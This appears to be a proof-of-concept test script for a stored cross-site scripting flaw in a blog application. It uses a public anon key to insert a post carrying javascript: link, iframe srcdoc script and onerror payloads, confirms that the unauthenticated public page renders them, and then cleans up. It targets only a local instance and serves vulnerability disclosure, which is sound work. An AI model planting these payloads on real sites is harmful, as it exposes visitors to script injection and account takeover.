// SN-003: Stored XSS in blog_html. Planted with the public anon key (see SN-001; an
// authenticated author can plant the same content via storeArticles, which also performs
// no sanitisation). Rendered unsanitised by ReactHtmlParser on the UNAUTHENTICATED
// public page /article/public/[id].
import fs from 'fs';
const env = Object.fromEntries(fs.readFileSync('/home/hatch/workspace/supanext-cve-hunt/live-repro/keys.env','utf8').trim().split('\n').map(l=>l.split(/=(.*)/s).slice(0,2)));
const REST='http://127.0.0.1:3001'; const APP='http://127.0.0.1:3100';
const H={apikey:env.ANON, Authorization:`Bearer ${env.ANON}`,'Content-Type':'application/json',Prefer:'return=representation'};
let pass=0,fail=0; const check=(n,c)=>{console.log((c?'PASS':'FAIL')+' | '+n); c?pass++:fail++;};
const PAYLOAD='<p>poc</p><a href="javascript:alert(11)">CLICKME</a><iframe srcdoc="<script>alert(12)</script>"></iframe><img src=x onerror="alert(17)">';
const slug='xss-harness-'+Date.now();
// author row for embed (attacker author)
const authors=await (await fetch(`${REST}/author?select=author_id&user_id=eq.user_attacker`,{headers:H})).json();
const cats=await (await fetch(`${REST}/category?select=cat_ref&user_id=eq.user_attacker`,{headers:H})).json();
const ins=await (await fetch(`${REST}/blog`,{method:'POST',headers:H,body:JSON.stringify({user_id:'user_attacker',title:'XSS Harness',slug,blog_html:PAYLOAD,published:true,shareable:true,image:'https://images.unsplash.com/photo-1.jpg',image_alt:'x',category_id:cats[0].cat_ref,author_id:authors[0].author_id,subtitle:'s',keywords:['a']})})).json();
check('payload planted (persisted blog row)', Array.isArray(ins)&&ins[0]?.blog_html===PAYLOAD);
const id=ins[0].id;
const html=await (await fetch(`${APP}/article/public/${id}`)).text();
check('CONTROL benign page has no payload (other article)', !(await (await fetch(`${APP}/article/public/1`)).text()).includes('CLICKME'));
check('javascript: href rendered verbatim in public page HTML', html.includes('<a href="javascript:alert(11)"'));
check('iframe srcdoc with script delivered in public page HTML', html.includes('srcDoc=')&&html.includes('alert(12)'));
check('onerror handler present in client React (Flight) tree', html.includes('onerror')&&html.includes('alert(17)'));
// cleanup
await fetch(`${REST}/blog?id=eq.${id}`,{method:'DELETE',headers:H});
console.log(`RESULT ${pass}/${pass+fail} passed`); process.exit(fail?1:0);
